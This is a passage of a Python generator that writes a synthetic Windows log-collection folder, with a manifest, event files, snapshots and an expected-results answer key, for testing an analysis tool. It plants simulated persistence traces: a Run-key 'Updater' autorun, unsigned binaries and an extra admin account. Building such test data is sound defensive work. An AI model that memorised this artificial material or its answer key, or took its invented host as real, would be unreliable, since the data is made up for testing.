            _rec(KEYS_AUTORUNS, location="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                 name="Updater", command=UPD, scope="HKCU", type="registry"))
        snaps["signatures"].append(_rec(KEYS_SIGNATURES, path=UPD, exists=True, status="NotSigned"))
        snaps["signatures"].append(_rec(KEYS_SIGNATURES, path=UPDSVC, exists=True, status="NotSigned"))
        snaps["local_admins"].append(_rec(KEYS_LOCAL_ADMINS, name="TESTHOST\\svc_backup", sid=SVC_BACKUP_SID))
        snaps["local_users"].append(_rec(KEYS_LOCAL_USERS, name="svc_backup", sid=SVC_BACKUP_SID))

    snaps["autoruns"].append(
        _rec(KEYS_AUTORUNS, name="SecurityHealth", command="%windir%\\system32\\SecurityHealthSystray.exe",
             scope="HKLM"))

    return snaps


# ---------------------------------------------------------------------------
# Manifest
# ---------------------------------------------------------------------------

def _channel_entries(per_channel: dict[str, list[dict]]) -> list[dict]:
    entries = []
    for name in CHANNELS:
        events = per_channel.get(name, [])
        log_type = "Administrative" if name in ADMIN_CHANNELS else "Operational"
        if events:
            entries.append({
                "name": name, "file": f"events/{_sanitize(name)}.jsonl", "status": "collected",
                "enabled": True, "log_type": log_type, "max_size_bytes": 20971520,
                "record_count_total": len(events), "events_in_window": len(events), "truncated": False,
                "oldest_utc": _fmt_utc(WINDOW_START), "newest_utc": events[-1]["ts_utc"], "error": None,
            })
        else:
            entries.append({
                "name": name, "file": None, "status": "empty", "enabled": True, "log_type": log_type,
                "max_size_bytes": 20971520, "record_count_total": 0, "events_in_window": 0, "truncated": False,
                "oldest_utc": None, "newest_utc": None, "error": None,
            })
    entries.append({
        "name": CH_DRIVERS, "file": None, "status": "disabled", "enabled": False, "log_type": "Operational",
        "max_size_bytes": None, "record_count_total": 0, "events_in_window": 0, "truncated": False,
        "oldest_utc": None, "newest_utc": None, "error": None,
    })
    entries.append({
        "name": CH_SMB, "file": None, "status": "empty", "enabled": True, "log_type": "Operational",
        "max_size_bytes": 20971520, "record_count_total": 0, "events_in_window": 0, "truncated": False,
        "oldest_utc": None, "newest_utc": None, "error": None,
    })
    return entries


def _manifest(per_channel: dict[str, list[dict]], snapshot_counts: dict[str, int]) -> dict:
    return {
        "schema_version": 1,
        "collector": {"name": "windanal-collector", "version": "0.1.0", "ps_version": "7.6.11",
                      "ps_edition": "Core"},
        "host": {"name": HOST, "fqdn": HOST, "os_caption": "Microsoft Windows 11 Home",
                 "os_version": "10.0.26300", "os_build": "26300", "domain": "WORKGROUP", "domain_joined": False},
        "timezone": {"id": "W. Europe Standard Time", "display": "(UTC+01:00) Amsterdam",
                     "base_utc_offset_minutes": 60, "current_utc_offset_minutes": 60, "supports_dst": True},
        "collected_utc": COLLECTED_UTC,
        "window": {"start_utc": _fmt_utc(WINDOW_START), "end_utc": _fmt_utc(WINDOW_END), "days": 14},
        "mode": {"elevated": True, "source": "live", "evtx_paths": []},
        "options": {"include_message": False, "max_events_per_channel": None, "skip_snapshots": False,
                    "include_ps_history": False},
        "channels": _channel_entries(per_channel),
        "telemetry": {
            "audit_policy": [
                {"subcategory": "Process Creation", "guid": "{0CCE922B-69AE-11D9-BED3-505054503030}",
                 "inclusion_setting": "Success"},
                {"subcategory": "Logon", "guid": "{0CCE9215-69AE-11D9-BED3-505054503030}",
                 "inclusion_setting": "Success and Failure"},
            ],
            "process_cmdline_auditing": True,
            "script_block_logging": False,
            "firewall_logging": [
                {"profile": name, "enabled": True, "log_allowed": False, "log_blocked": False,
                 "log_file": None, "log_max_kb": None}
                for name in ("Domain", "Private", "Public")
            ],
            "sysmon": {"installed": False, "service": None, "channel_readable": None},
            "srum": {"status": "skipped", "path": None, "recovered": None, "error": None},
            "prefetch": {"status": "skipped", "enabled": None, "error": None},
        },
        "snapshots": [
            {"name": name, "file": f"snapshot/{name}.json", "status": "ok", "count": snapshot_counts[name],
             "error": None}
            for name in SNAPSHOT_KEYS
        ],
        "errors": [],
        "duration_seconds": 1.0,
    }


# ---------------------------------------------------------------------------
# Writing
# ---------------------------------------------------------------------------

def _write_text(path: Path, text: str) -> None:
    with path.open("w", encoding="utf-8", newline="\n") as fh:
        fh.write(text)


def _clear_generated(out_dir: Path) -> None:
    """Remove only the files this generator writes, so stale output cannot linger."""
    for name in ("manifest.json", "expected.json"):
        target = out_dir / name
        if target.is_file():
            target.unlink()
    for sub, pattern in (("events", "*.jsonl"), ("snapshot", "*.json")):
        folder = out_dir / sub
        if folder.is_dir():
            for target in folder.glob(pattern):
                target.unlink()


def make_collection(out_dir, *, anomalies: bool = True, seed: int = 7) -> Path:
    """Write a synthetic collector output folder and return its path."""
    out_dir = Path(out_dir)
    rng = random.Random(seed)
    (out_dir / "events").mkdir(parents=True, exist_ok=True)
    (out_dir / "snapshot").mkdir(parents=True, exist_ok=True)
    _clear_generated(out_dir)

    ev = _Events(rng)
    for day_no in range(14):
        day = DAY0 + timedelta(days=day_no)
        _baseline(ev, day, day.weekday(), day_no)
    if anomalies:
        _anomalies(ev)

    per_channel = _compile(ev.rows)
    for channel in CHANNELS:
        events = per_channel.get(channel, [])
        if not events:
            continue
        lines = [json.dumps(rec, ensure_ascii=False, separators=(",", ":")) for rec in events]
        _write_text(out_dir / "events" / f"{_sanitize(channel)}.jsonl", "\n".join(lines) + "\n")

    snapshots = _snapshot_items(anomalies)
    snapshot_counts: dict[str, int] = {}
    for name in SNAPSHOT_KEYS:
        items = snapshots[name]
        snapshot_counts[name] = len(items)
        envelope = {
            "schema_version": 1,
            "snapshot": name,
            "host": HOST,
            "collected_utc": COLLECTED_UTC,
            "elevated": True,
            "status": "ok",
            "error": None,
            "items": items,
        }
        _write_text(out_dir / "snapshot" / f"{name}.json",
                    json.dumps(envelope, indent=2, ensure_ascii=False) + "\n")

    manifest = _manifest(per_channel, snapshot_counts)
    _write_text(out_dir / "manifest.json", json.dumps(manifest, indent=2, ensure_ascii=False) + "\n")

    expected_path = out_dir / "expected.json"
    if anomalies:
        expected = [
            {"anomaly": anomaly, "rule": rule, "min_severity": severity, "entity_contains": entity}
            for anomaly, rule, severity, entity in EXPECTED
        ]
        _write_text(expected_path, json.dumps(expected, indent=2, ensure_ascii=False) + "\n")
    elif expected_path.is_file():
        expected_path.unlink()

    return out_dir


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Generate a deterministic synthetic windanal collection.")
    parser.add_argument("out_dir", type=Path, help="output folder (created or overwritten)")
    parser.add_argument("--clean", action="store_true", help="omit all anomalies (anomalies=False)")
    args = parser.parse_args(argv)
    path = make_collection(args.out_dir, anomalies=not args.clean)
    print(path)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
